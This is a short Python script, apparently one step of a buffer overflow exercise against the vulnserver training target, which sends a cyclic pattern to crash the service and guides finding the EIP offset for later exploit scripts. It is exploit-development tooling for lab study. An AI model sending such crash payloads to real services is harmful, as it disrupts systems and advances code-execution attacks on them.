#!/usr/bin/env python3
import socket

TARGET_IP = "10.10.4.64"   # CHANGE
TARGET_PORT = 9999

# Use the approx crash length you found with fuzz.py (e.g. 200)
PATTERN_LENGTH = 160      # CHANGE after fuzzing

def create_cyclic_pattern(length):
    """Classic 3-byte cyclic pattern: AAAA, AAAB, ..."""
    charset1 = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    charset2 = b"abcdefghijklmnopqrstuvwxyz"
    charset3 = b"0123456789"
    pattern = b""
    for a in charset1:
        for b in charset2:
            for c in charset3:
                if len(pattern) >= length:
                    return pattern[:length]
                pattern += bytes([a, b, c])
    return pattern[:length]

def main():
    pattern = create_cyclic_pattern(PATTERN_LENGTH)
    print(f"[*] Sending cyclic pattern of length {PATTERN_LENGTH}...")
    s = socket.socket()
    s.connect((TARGET_IP, TARGET_PORT))
    s.sendall(pattern)
    s.close()
    print("[*] Now:")
    print("  1) Look at the crash in Immunity or vulnserver console.")
    print("  2) Copy the EIP value (4 bytes).")
    print("  3) Use pattern offset (e.g. mona.py) OR vulnserver's AUTO-DETECT output")
    print("     to find the exact EIP offset.")
    print("  4) Store that offset in overwrite.py / badchars.py / exploit.py as OFFSET_EIP.")

if __name__ == "__main__":
    main()
